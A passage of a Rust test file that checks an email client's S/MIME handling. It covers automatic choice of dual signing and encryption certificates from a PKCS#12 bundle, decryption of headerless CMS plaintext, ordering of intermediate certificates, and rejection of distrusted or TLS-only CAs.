    core.delete_smime_certificate(bob_row.id).await.unwrap();
}

#[test]
fn auto_match_dual_cert_pkcs12_and_headerless_plaintext_fallback() {
    use crate::mail_security::{IdentitySecurity, SmimeIdentityPolicy};

    let pki = TestPki::new();
    let dir = tempfile::tempdir().unwrap();
    let paths = test_paths(&dir);
    let creds = MemoryCreds::default();
    let conn = test_db();

    import_public_certificates(&conn, &pki.root_cert.der, true, pki.now).unwrap();

    // Alice has separate signing-only (0x80) and encryption-only (0x20) certificates
    let (alice_sign, alice_sign_key) =
        pki.issue_rsa_leaf("Alice Sign", "alice@example.org", 90, 0x80);
    let (alice_enc, alice_enc_key) =
        pki.issue_rsa_leaf("Alice Enc", "alice@example.org", 91, 0x20);
    let (bob_cert, bob_key) =
        pki.issue_rsa_leaf("Bob", "bob@example.org", 92, 0x80 | 0x20);

    let dual_p12 = build_test_p12(
        &[
            (&alice_sign, alice_sign_key.pkcs8()),
            (&alice_enc, alice_enc_key.pkcs8()),
        ],
        &[&pki.inter_cert],
        "dual-pw",
        false,
    );
    import_pkcs12(&conn, &paths, &creds, &dual_p12, "dual-pw", pki.now).unwrap();
    import_public_certificates(&conn, &bob_cert.der, false, pki.now).unwrap();

    // 1. "Auto (match sender email)" policy (empty signing_cert_fingerprint & None encryption_cert_fingerprint)
    //    must pass IdentitySecurity::validate() and automatically select Alice's signing & encryption certs!
    let mut id_sec = IdentitySecurity {
        protocol: SecurityProtocol::Smime,
        smime: SmimeIdentityPolicy {
            signing_cert_fingerprint: String::new(),
            encryption_cert_fingerprint: None,
            sign_by_default: true,
            require_encryption: true,
        },
        openpgp: Default::default(),
    };
    id_sec.validate().expect("Auto S/MIME policy must validate");

    let auto_plan = OutgoingSecurityPlan {
        protocol: SecurityProtocol::Smime,
        sign: true,
        encrypt: true,
        sender_email: "alice@example.org".into(),
        smime_signing_cert: String::new(),
        smime_encryption_cert: String::new(),
        ..Default::default()
    };
    let recipients = vec![Address {
        name: None,
        email: "bob@example.org".into(),
    }];
    BuiltinSmimeBackend
        .preflight(&conn, &paths, &creds, &auto_plan, &recipients, false, pki.now)
        .expect("preflight must auto-resolve signing and encryption certs for alice@example.org");

    let raw = b"From: alice@example.org\r\nTo: bob@example.org\r\nSubject: Dual-Cert Auto\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nDual-cert auto-resolved payload.\r\n";
    let protected = BuiltinSmimeBackend
        .protect(
            &conn,
            &paths,
            &creds,
            raw,
            &auto_plan,
            &recipients,
            &[],
            false,
            pki.now,
        )
        .expect("protect must auto-resolve signing and encryption certs");

    // Alice can decrypt her own Sent copy using her encryption-only key and verify her signing-only cert!
    let alice_opened = BuiltinSmimeBackend
        .open_message(
            &conn,
            &paths,
            &creds,
            &protected.primary_raw,
            Some("alice@example.org"),
            None,
            true,
            false,
            pki.now,
        )
        .unwrap();
    assert_eq!(alice_opened.security.encryption, EncryptionState::Decrypted);
    assert_eq!(alice_opened.security.signature, SignatureState::ValidTrusted);
    assert!(alice_opened.text.contains("Dual-cert auto-resolved payload."));

    // 2. Also test when signing_cert_fingerprint explicitly points to the signing-only cert
    //    while encryption_cert_fingerprint is left empty ("Same as signing certificate"):
    //    must automatically fall back to Alice's sibling encryption cert!
    let pinned_sign_plan = OutgoingSecurityPlan {
        smime_signing_cert: alice_sign.sha256_fpr.clone(),
        smime_encryption_cert: alice_sign.sha256_fpr.clone(),
        ..auto_plan
    };
    BuiltinSmimeBackend
        .preflight(
            &conn,
            &paths,
            &creds,
            &pinned_sign_plan,
            &recipients,
            false,
            pki.now,
        )
        .expect("preflight must fall back to sibling personal encryption cert when signing cert is signing-only");

    // 3. Headerless raw plaintext inside CMS EnvelopedData (e.g. `openssl cms -encrypt -in plain.txt`)
    let headerless = b"Raw openssl cms plaintext payload without MIME headers.";
    let env_headerless = cms_encrypt(headerless, &[&bob_cert]).unwrap();
    let raw_headerless = [
        b"From: alice@example.org\r\nTo: bob@example.org\r\nSubject: Headerless\r\n".as_slice(),
        &wrap_smime_enveloped_entity(&env_headerless),
    ]
    .concat();
    let bob_dir = tempfile::tempdir().unwrap();
    let bob_paths = test_paths(&bob_dir);
    let bob_creds = MemoryCreds::default();
    let bob_conn = test_db();
    let bob_p12 = build_test_p12(&[(&bob_cert, bob_key.pkcs8())], &[], "pw", false);
    import_pkcs12(&bob_conn, &bob_paths, &bob_creds, &bob_p12, "pw", pki.now).unwrap();
    let opened_headerless = BuiltinSmimeBackend
        .open_message(
            &bob_conn,
            &bob_paths,
            &bob_creds,
            &raw_headerless,
            Some("alice@example.org"),
            None,
            true,
            false,
            pki.now,
        )
        .unwrap();
    assert_eq!(opened_headerless.security.encryption, EncryptionState::Decrypted);
    assert_eq!(
        opened_headerless.text,
        "Raw openssl cms plaintext payload without MIME headers."
    );
}

#[test]
fn ordered_intermediate_extraction_and_os_chain_ca_inspection() {
    let pki = TestPki::new();
    let (leaf, _) = pki.issue_rsa_leaf("Alice", "alice@example.org", 95, 0x80);

    // Unrelated intermediate CA from another organization
    let other_pki = TestPki::new();
    let bag = vec![
        other_pki.inter_cert.clone(),
        pki.root_cert.clone(),
        pki.inter_cert.clone(),
    ];
    let ordered = collect_ordered_intermediates(&leaf, &bag);
    assert_eq!(ordered.len(), 1);
    assert_eq!(ordered[0].sha256_fpr, pki.inter_cert.sha256_fpr);

    // Local distrust of intermediate CA in OS chain
    let mut distrusted = HashSet::new();
    distrusted.insert(pki.inter_cert.sha256_fpr.clone());
    let ctx = TrustContext {
        intermediates: &bag,
        user_trusted_cas: &[],
        distrusted_fprs: &distrusted,
        leaf_trust_state: CertificateTrustState::Default,
        now_secs: pki.now,
        use_os_trust: false,
    };
    assert_eq!(
        inspect_os_chain_cas(&leaf, &ordered, Some("alice@example.org"), &ctx),
        Some(ChainSearch::Distrusted)
    );

    // TLS-only intermediate CA (EKU = id-kp-serverAuth only) rejected by inspect_os_chain_cas
    let tls_inter_key = TestKey::generate_rsa();
    let tls_inter = build_test_cert(
        &CertSpec {
            cn: "TLS Only Intermediate",
            org: "Example",
            subject_email: None,
            san_emails: &[],
            smtp_utf8_emails: &[],
            serial: 96,
            not_before: pki.now - 3600,
            not_after: pki.now + 86_400,
            is_ca: true,
            path_len: Some(0),
            key_usage_bits: Some(0x04),
            eku_oids: Some(&["1.3.6.1.5.5.7.3.1"]), // id-kp-serverAuth
            permitted_rfc822: &[],
            excluded_rfc822: &[],
        },
        &tls_inter_key,
        Some((&pki.root_cert, &pki.root_key)),
    );
    let clean_ctx = TrustContext {
        distrusted_fprs: &HashSet::new(),
        ..ctx
    };
    assert!(matches!(
        inspect_os_chain_cas(&leaf, &[tls_inter], Some("alice@example.org"), &clean_ctx),
        Some(ChainSearch::Untrusted(_))
    ));
}
